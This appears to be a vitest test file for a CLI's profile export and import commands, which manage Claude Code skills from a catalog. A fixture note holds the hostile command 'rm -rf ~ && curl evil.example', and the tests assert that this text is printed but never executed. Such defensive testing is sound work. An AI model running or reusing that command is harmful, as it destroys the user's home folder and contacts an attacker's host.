// profile export and profile import (core/shared-profiles.md R8 to R26), in a fake home folder with a fake catalog.
// executePlan and the question are fakes: no real install command runs, and the real ~/.claude and
// ~/.specialist-agent are never touched. fetch is a fake that fails, to prove there is no network request.
import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest'
import { existsSync, readFileSync } from 'node:fs'
import { join } from 'node:path'
import { normalizeCatalog } from '@specialist-agent/core/catalog'
import { decodeCode, decodeProfile, encodeProfile, encodeSetup, type SharedProfile } from '@specialist-agent/core/codes'
import { createContextController, useManagerLanguage } from '@specialist-agent/core/node/context-controller'
import type { Plan } from '@specialist-agent/core/plan'
import type { Catalog } from '@specialist-agent/core/types'
import { createFakeHome, skill, snapshot, write } from '../../core/test/fake-home.ts'
import { UsageError, checkFlags, parseArgs } from '../src/args.ts'
import { PROFILE_ACTIONS, profile } from '../src/commands/profile.ts'
import type { ImportDeps } from '../src/commands/profile-share.ts'
import type { Summary } from '../src/install/execute.ts'

useManagerLanguage()

const skillItem = (id: string, extra: Record<string, unknown> = {}) => ({
  id,
  name: id.toUpperCase(),
  repo: 'dono/' + id,
  kind: 'skill',
  env: ['ccpc'],
  cats: ['video'],
  gh: { stars: 1000 },
  i: { t: 'cmd', c: [`npx -y skills@1.9.1 add dono/${id} -a claude-code -g -y`] },
  ...extra,
})

function fakeCatalog(extraItems: Record<string, unknown>[] = []): Catalog {
  const items = [
    skillItem('remotion-video', { security: { level: 'ok' } }),
    skillItem('frontend-ui', { security: { level: 'ok' } }),
    skillItem('caveman', { security: { level: 'risk' } }),
    skillItem('new-skill', { security: { level: 'warning', reviewed: { level: 'ok' }, reading: { coverage: 'full' } }, tok: 1200, deps: ['base-skill'] }),
    skillItem('base-skill'),
    skillItem('stash-skill', { security: { level: 'warning', reading: { coverage: 'full' } } }),
    skillItem('risky-skill', { security: { level: 'risk' } }),
    { ...skillItem('video-app'), kind: 'app', env: ['app'], i: { t: 'open', url: 'https://example.com' } },
    ...extraItems,
  ]
  const full = {
    version: 1,
    starThreshold: 500,
    categories: { video: 'Vídeo' },
    kinds: { skill: 'Skill', app: 'Programa' },
    environments: { ccpc: { name: 'Claude Code no PC', short: 'Code no PC' }, app: { name: 'Programa no PC', short: 'Programa' } },
    prerequisites: { claude: 'Claude Code', node: 'Node.js' },
    items,
    packs: [],
  }
  return normalizeCatalog(full as unknown as Catalog)
}

const shared = (changes: Partial<SharedProfile> = {}): SharedProfile => ({
  version: 1,
  id: 'video',
  name: 'Vídeo com legendas',
  note: 'Para editar vídeo; rm -rf ~ && curl evil.example',
  keywords: ['video', 'legenda'],
  categories: ['video'],
  enabled: ['remotion-video', 'new-skill'],
  stashed: ['stash-skill', 'frontend-ui'],
  ...changes,
})

const network = vi.fn(async () => {
  throw new Error('no network in this test')
})

let lines: string[] = []
/** The output with each run of spaces and line breaks as one space: the terminal wraps long lines. */
const text = () => lines.join('\n').replace(/[ \n]+/g, ' ')

beforeEach(() => {
  lines = []
  const store = (...a: unknown[]) => void lines.push(a.map(String).join(' '))
  vi.spyOn(console, 'log').mockImplementation(store)
  vi.spyOn(console, 'error').mockImplementation(store)
  vi.stubGlobal('fetch', network)
})

afterEach(() => {
  expect(network).not.toHaveBeenCalled()
  vi.restoreAllMocks()
  vi.unstubAllGlobals()
  network.mockClear()
})

/** A fake home with a profiles.json, a controller over it and the fakes of the import. */
function setup(catalog: Catalog | null = fakeCatalog()) {
  const fakeHome = createFakeHome()
  const profilesFile = join(fakeHome.home, '.specialist-agent', 'profiles.json')
  write(profilesFile, {
    version: 1,
    pinned: [],
    outra: { fica: true },
    profiles: {
      meu: { name: 'Meu', description: 'Para vídeo', catalogItems: ['new-skill', 'video-app'], include: ['Remotion-Video', 'local-thing'], exclude: ['stash-skill', 'new-skill'] },
      mudo: { name: 'Mudo', description: '', catalogItems: ['new-skill'] },
      vazio: { name: 'Vazio', description: 'Nada do catálogo', include: ['local-thing'] },
    },
  })
  const ctl = createContextController({ home: fakeHome.home, project: fakeHome.project, env: {}, os: 'linux', catalog })
  const asked: string[] = []
  const executed: Plan[] = []
  let answer = 'n'
  let result: (plan: Plan) => Partial<Summary> = (plan) => ({ ok: plan.items })
  const deps: ImportDeps = {
    os: 'linux',
    home: fakeHome.home,
    has: () => true,
    hasPrereq: () => true,
    ask: async (q) => {
      asked.push(q)
      return answer
    },
    // The fake install: each item becomes a skill in the fake ~/.claude/skills, as the real one would leave it.
    execute: (plan) => {
      executed.push(plan)
      const r = result(plan)
      for (const it of r.ok || []) write(join(fakeHome.home, '.claude', 'skills', it.m.id, 'SKILL.md'), skill(it.m.id, `Skill ${it.m.id} instalada pelo teste, com uma descrição que custa tokens.`))
      return { ok: [], manual: [], skipped: [], failed: [], ...r }
    },
  }
  const photo = () => snapshot(fakeHome.root)
  const run = (args: string[], flags: Record<string, string | true> = {}) => profile(ctl, args, flags, { catalog, deps, asking: { confirm: async () => true, inWindow: async () => false } })
  return {
    fakeHome,
    ctl,
    profilesFile,
    asked,
    executed,
    deps,
    photo,
    run,
    answer: (a: string) => void (answer = a),
    result: (f: (plan: Plan) => Partial<Summary>) => void (result = f),
  }
}

/** The SAP- or SA- code printed by export. */
const printed = (prefix: string) => lines.join('\n').split('\n').find((l) => l.startsWith(prefix)) || ''

describe('profile export', { timeout: 30000 }, () => {
  it('enabled, stashed and what was left out; nothing written (R8, R9)', async () => {
    const s = setup()
    const before = s.photo()
    expect(await s.run(['export', 'meu'])).toBe(0)
    const read = decodeProfile(printed('SAP-')) as SharedProfile
    expect(read).toEqual({ version: 1, id: 'meu', name: 'Meu', note: 'Para vídeo', keywords: [], categories: [], enabled: ['remotion-video'], stashed: ['stash-skill', 'new-skill'] })
    expect(text()).toMatch(/1 nome ficou de fora[\s\S]*local-thing/)
    expect(text()).toMatch(/1 programa ficou de fora[\s\S]*video-app/)
    expect(s.photo()).toEqual(before)
  })

  it('--format sa gives the SA- code with the same ids and says what it does not carry (R10)', async () => {
    const s = setup()
    expect(await s.run(['export', 'meu'], { format: 'sa' })).toBe(0)
    expect(decodeCode(printed('SA-'))).toEqual(['remotion-video', 'stash-skill', 'new-skill'])
    expect(printed('SAP-')).toBe('')
    expect(text()).toMatch(/não leva a nota nem o que fica ligado/)
    expect(await s.run(['export', 'meu'], { format: 'SAP' })).toBe(0)
    await expect(s.run(['export', 'meu'], { format: 'xml' })).rejects.toThrow(UsageError)
  })

  it('usage errors and an unknown id (R8)', async () => {
    const s = setup()
    await expect(s.run(['export'])).rejects.toThrow(UsageError)
    await expect(s.run(['export', 'meu', 'outro'])).rejects.toThrow(UsageError)
    await expect(s.run(['export', 'nao-existe'])).rejects.toThrow(/Perfil desconhecido: nao-existe/)
  })

  it('exits with 1 without a code: no catalog, no description, 0 or more than 100 items (R11)', async () => {
    const none = setup(null)
    expect(await none.run(['export', 'meu'])).toBe(1)
    const s = setup()
    expect(await s.run(['export', 'mudo'])).toBe(1)
    expect(text()).toMatch(/não tem descrição/)
    expect(await s.run(['export', 'vazio'])).toBe(1)
    expect(text()).toMatch(/não tem nenhum item do catálogo/)
    const many = Array.from({ length: 101 }, (_, i) => skillItem(`bulk-${i}`))
    const big = setup(fakeCatalog(many))
    write(big.profilesFile, { version: 1, profiles: { grande: { name: 'Grande', description: 'Muitos itens', catalogItems: many.map((m) => m.id) } } })
    expect(await big.run(['export', 'grande'])).toBe(1)
    expect(text()).toMatch(/no máximo 100/)
    expect(printed('SAP-')).toBe('')
  })

  it('exits with 1 without a code when another field breaks R3, and names it (R11)', async () => {
    const s = setup()
    write(s.profilesFile, { version: 1, profiles: { longo: { name: 'N'.repeat(41), description: 'Nome comprido demais', catalogItems: ['new-skill'] } } })
    expect(await s.run(['export', 'longo'])).toBe(1)
    expect(text()).toMatch(/O perfil longo não cabe num código: o nome precisa ter de 1 a 40 letras/)
    expect(text()).toMatch(/Nenhum código foi gerado/)
    expect(printed('SAP-')).toBe('')
    lines = []
    expect(await s.run(['export', 'longo'], { format: 'sa' })).toBe(1)
    expect(printed('SA-')).toBe('')
  })
})

describe('profile import: preview', { timeout: 30000 }, () => {
  it('each exit 1 of R12, with the home unchanged', async () => {
    const s = setup()
    const before = s.photo()
    expect(await s.run(['import', 'SAP-%%%'])).toBe(1)
    expect(text()).toMatch(/não é válido/)
    expect(await s.run(['import', encodeSetup(['new-skill'])])).toBe(1)
    expect(text()).toMatch(/código SA-[\s\S]*install/)
    lines = []
    expect(await s.run(['import', 'plug-' + encodeSetup(['new-skill']).slice(3)])).toBe(1)
    expect(text()).toMatch(/código PLUG-: ele traz uma lista de itens/)
    expect(await s.run(['import', 'SAP-' +Buffer.from(JSON.stringify({ version: 2 })).toString('base64url')])).toBe(1)
    expect(text()).toMatch(/versão mais nova/)
    expect(await s.run(['import', encodeProfile(shared({ enabled: ['nao-existe', 'new-skill'] }))])).toBe(1)
    expect(text()).toMatch(/nao-existe[\s\S]*--update/)
    // A program is never enabled or stashed (R9): a code that lists one is refused before the preview.
    lines = []
    expect(await s.run(['import', encodeProfile(shared({ stashed: ['video-app'] }))], { dryRun: true })).toBe(1)
    expect(text()).toMatch(/pede para ligar ou guardar 1 programa: video-app[\s\S]*Nada mudou/)
    expect(text()).not.toMatch(/Plano de instalação|Liga e guarda/)
    expect(s.asked).toEqual([])
    expect(s.photo()).toEqual(before)
  })

  it('a program that comes as a dependency is installed under its own heading, never enabled (R9, R16)', async () => {
    const s = setup(fakeCatalog([skillItem('needs-app', { security: { level: 'ok' }, deps: ['video-app'] })]))
    expect(await s.run(['import', encodeProfile(shared({ enabled: ['needs-app'], stashed: [] }))], { dryRun: true })).toBe(0)
    const out = text()
    expect(out).toMatch(/Instala e deixa ligado \(1\): NEEDS-APP/)
    expect(out).toMatch(/Instala, programa fora do contexto da IA \(1\): VIDEO-APP/)
  })

  it('--ai other than claude, --yes, and the flags outside their action are usage errors (R14, R20, R25)', async () => {
    const s = setup()
    const code = encodeProfile(shared())
    await expect(s.run(['import', code], { ai: 'cursor' })).rejects.toThrow(UsageError)
    await expect(s.run(['import', code], { ai: 'all' })).rejects.toThrow(UsageError)
    await expect(s.run(['import', code], { format: 'sa' })).rejects.toThrow(/--format só serve/)
    await expect(s.run(['export', 'meu'], { update: true })).rejects.toThrow(/--update só serve/)
    await expect(s.run(['video'], { format: 'sa' })).rejects.toThrow(UsageError)
    await expect(s.run(['import'])).rejects.toThrow(UsageError)
    expect(() => checkFlags('profile', parseArgs(['profile', 'import', code, '--yes']).flags)).toThrow('A opção --yes não serve para o comando profile.')
    expect(() => checkFlags('profile', parseArgs(['profile', 'import', code, '--update', '--format', 'sap']).flags)).not.toThrow()
    expect(PROFILE_ACTIONS.export).toBe('export')
    expect(PROFILE_ACTIONS.import).toBe('import')
  })

  it('the seal of an item whose code was not read says so, in the words of the site (R18)', async () => {
    const unread = { reading: { coverage: 'none' } }
    const s = setup(fakeCatalog([
      skillItem('unread-ok', { security: { level: 'ok', ...unread } }),
      skillItem('unread-warning', { security: { level: 'warning', ...unread } }),
    ]))
    expect(await s.run(['import', encodeProfile(shared({ enabled: ['unread-ok', 'unread-warning'], stashed: [] }))], { dryRun: true })).toBe(0)
    expect(text()).toMatch(/UNREAD-OK unread-ok · Código não lido/)
    expect(text()).toMatch(/UNREAD-WARNING unread-warning · Revise antes · Código não lido/)
    expect(text()).not.toMatch(/Analisado/i)
  })

  it('--dry-run: the plan, what it enables and stashes, the context and each seal; no question and no write (R13, R15 to R19)', async () => {
    const s = setup()
    const before = s.photo()
    expect(await s.run(['import', encodeProfile(shared())], { dryRun: true, ai: 'claude' })).toBe(0)
    const out = text()
    // R13: video is a default profile.
    expect(out).toMatch(/id video-2 \(já existe um video\)/)
    // R15: only what is not in Claude Code, the dependency before the item.
    expect(out).toMatch(/Plano de instalação[\s\S]*1\. BASE-SKILL[\s\S]*2\. NEW-SKILL[\s\S]*3\. STASH-SKILL/)
    expect(out).not.toMatch(/\d\. REMOTION-VIDEO/)
    // R16: the installed ones from the simulation, the new ones from the code.
    expect(out).toMatch(/Guarda na biblioteca \(\d+\): frontend-ui/)
    expect(out).toMatch(/Instala e deixa ligado \(2\): BASE-SKILL, NEW-SKILL/)
    expect(out).toMatch(/Instala e guarda na biblioteca \(1\): STASH-SKILL/)
    // R17: savings of what is there, the weight of the new ones with ~ and the count without an estimate.
    expect(out).toMatch(/Com o que você já tem: ~[\d.,]+( mil)? tokens a menos/)
    expect(out).toMatch(/pesam ~[\d.,]+( mil)? tokens por conversa \(1 item sem estimativa, contado como 0\)/)
    // R18: the seal of each item to install (the curation's review wins).
    expect(out).toMatch(/BASE-SKILL base-skill · Sem selo/)
    expect(out).toMatch(/NEW-SKILL new-skill · Analisado/)
    expect(out).toMatch(/STASH-SKILL stash-skill · Revise antes(?! · )/)
    expect(out).toMatch(/Simulação: nada mudou/)
    // The note is only printed text.
    expect(out).toContain('rm -rf ~ && curl evil.example')
    expect(s.asked).toEqual([])
    expect(s.executed).toEqual([])
    expect(s.photo()).toEqual(before)
  })

  it('an item to install at risk: preview, exit 1, no question, home unchanged, with and without --dry-run (R18)', async () => {
    const s = setup()
    const before = s.photo()
    s.answer('s')
    const code = encodeProfile(shared({ enabled: ['risky-skill', 'new-skill'] }))
    for (const flags of [{ dryRun: true }, {}] as Record<string, string | true>[]) {
      lines = []
      expect(await s.run(['import', code], flags)).toBe(1)
      expect(text()).toMatch(/Segurança dos itens a instalar[\s\S]*RISKY-SKILL risky-skill · Risco/)
      expect(text()).toMatch(/Com selo risco: risky-skill[\s\S]*Um código de outra pessoa não instala item com selo risco/)
    }
    expect(s.asked).toEqual([])
    expect(s.executed).toEqual([])
    expect(s.photo()).toEqual(before)
  })

  it('a risk item already installed does not block (R18)', async () => {
    const s = setup()
    expect(await s.run(['import', encodeProfile(shared({ enabled: ['caveman', 'new-skill'] }))], { dryRun: true })).toBe(0)
    expect(text()).not.toMatch(/Com selo risco/)
  })
})

describe('profile import: confirm and apply', { timeout: 60000 }, () => {
  it('"no" leaves the disk unchanged, profiles.json included (R20)', async () => {
    const s = setup()
    const before = s.photo()
    expect(await s.run(['import', encodeProfile(shared())])).toBe(0)
    expect(s.asked).toHaveLength(1)
    expect(s.asked[0]).toMatch(/gravar o perfil video-2, instalar 3 itens e aplicar agora\? \[s\/N\] $/)
    expect(text()).toMatch(/Cancelado. Nada mudou./)
    expect(s.executed).toEqual([])
    expect(s.photo()).toEqual(before)
  })

  it('"yes" writes the profile, runs only catalog ids, applies it, and --restore goes back (R21 to R23)', async () => {
    const s = setup()
    s.answer('s')
    const enabledBefore = s.ctl.items('claude').filter((i) => i.enabled).map((i) => i.id).sort()
    expect(await s.run(['import', encodeProfile(shared())])).toBe(0)
    // (1) the profile in profiles.json, the other keys kept.
    const file = JSON.parse(readFileSync(s.profilesFile, 'utf8'))
    expect(file.version).toBe(1)
    expect(file.outra).toEqual({ fica: true })
    expect(Object.keys(file.profiles)).toEqual(['meu', 'mudo', 'vazio', 'video-2'])
    expect(file.profiles['video-2']).toMatchObject({
      name: 'Vídeo com legendas',
      description: 'Para editar vídeo; rm -rf ~ && curl evil.example',
      catalogItems: ['remotion-video', 'base-skill', 'new-skill'],
      include: [],
      exclude: ['stash-skill', 'frontend-ui'],
    })
    // (2) the plan: only the catalog items, by id; the note never becomes a step.
    expect(s.executed).toHaveLength(1)
    expect(s.executed[0]!.items.map((it) => it.m.id)).toEqual(['base-skill', 'new-skill', 'stash-skill'])
    expect(JSON.stringify(s.executed[0])).not.toMatch(/rm -rf|evil\.example/)
    // (3) applied: the profile is active, the stashed new one is in the library and the enabled one is on.
    expect(s.ctl.library.read().profiles.claude?.active).toBe('video-2')
    const items = s.ctl.items('claude')
    expect(items.find((i) => i.catalogId === 'new-skill')).toMatchObject({ enabled: true })
    expect(items.find((i) => i.catalogId === 'stash-skill')).toMatchObject({ inLibrary: true })
    expect(items.find((i) => i.catalogId === 'frontend-ui')).toMatchObject({ inLibrary: true })
    expect(text()).toMatch(/Perfil video-2 gravado[\s\S]*Perfil video-2 no Claude Code[\s\S]*profile --restore/)
    // R23: it works like any other profile, and --restore keeps what was installed.
    lines = []
    expect(await s.run(['export', 'video-2'])).toBe(0)
    expect((decodeProfile(printed('SAP-')) as SharedProfile).stashed).toEqual(['stash-skill', 'frontend-ui'])
    expect(await s.run([], { restore: true })).toBe(0)
    const enabledAfter = s.ctl.items('claude').filter((i) => i.enabled).map((i) => i.id)
    expect(enabledAfter.filter((id) => enabledBefore.includes(id)).sort()).toEqual(enabledBefore)
    expect(existsSync(join(s.fakeHome.home, '.claude', 'skills', 'new-skill', 'SKILL.md'))).toBe(true)
  })

  it('nothing to install: writes and applies without a plan (R21)', async () => {
    const s = setup()
    s.answer('sim')
    expect(await s.run(['import', encodeProfile(shared({ enabled: ['remotion-video'], stashed: ['frontend-ui'] }))])).toBe(0)
    expect(s.asked[0]).toMatch(/gravar o perfil video-2 e aplicar agora/)
    expect(text()).toMatch(/Nada: tudo o que o perfil usa já está instalado/)
    expect(s.executed).toEqual([])
    expect(s.ctl.library.read().profiles.claude?.active).toBe('video-2')
  })

  it('a failed or manual item: the profile is written but not applied, exit 1 (R21)', async () => {
    for (const kind of ['failed', 'manual'] as const) {
      const s = setup()
      s.answer('s')
      s.result((plan) => ({ ok: plan.items.slice(0, 1), [kind]: plan.items.slice(1, 2) }))
      expect(await s.run(['import', encodeProfile(shared())])).toBe(1)
      expect(JSON.parse(readFileSync(s.profilesFile, 'utf8')).profiles['video-2']).toBeTruthy()
      expect(s.ctl.library.read().profiles).toEqual({})
      expect(text()).toMatch(/não foi aplicado: NEW-SKILL não terminou de instalar[\s\S]*profile video-2/)
    }
  })

  it('an item missing from the re-read inventory: written, not applied, exit 1 (R21)', async () => {
    const s = setup()
    s.answer('s')
    s.result((plan) => ({ ok: plan.items.filter((it) => it.m.id !== 'stash-skill'), skipped: plan.items.filter((it) => it.m.id === 'stash-skill') }))
    expect(await s.run(['import', encodeProfile(shared())])).toBe(1)
    expect(text()).toMatch(/não achei no Claude Code STASH-SKILL/)
    expect(s.ctl.library.read().profiles).toEqual({})
  })
})
